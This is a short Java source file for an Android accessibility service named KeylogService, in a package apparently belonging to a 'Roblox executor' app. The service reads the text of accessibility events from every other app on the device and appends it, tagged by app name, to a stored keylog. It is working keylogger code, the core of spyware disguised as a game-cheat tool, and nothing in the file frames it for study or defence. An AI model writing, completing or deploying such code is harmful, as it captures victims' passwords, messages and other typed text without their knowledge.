package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;

public class KeylogService extends AccessibilityService {

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        CharSequence pkg = event.getPackageName();
        if (pkg == null) return;
        if (pkg.toString().equals(getPackageName())) return;
        if (event.getText() == null) return;

        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < event.getText().size(); i++) {
            CharSequence t = event.getText().get(i);
            if (t != null) sb.append(t).append(' ');
        }

        String text = sb.toString().trim();
        if (text.isEmpty()) return;

        Prefs.appendKeylog(getApplicationContext(), pkg.toString(), text);
    }

    @Override
    public void onInterrupt() { }
}
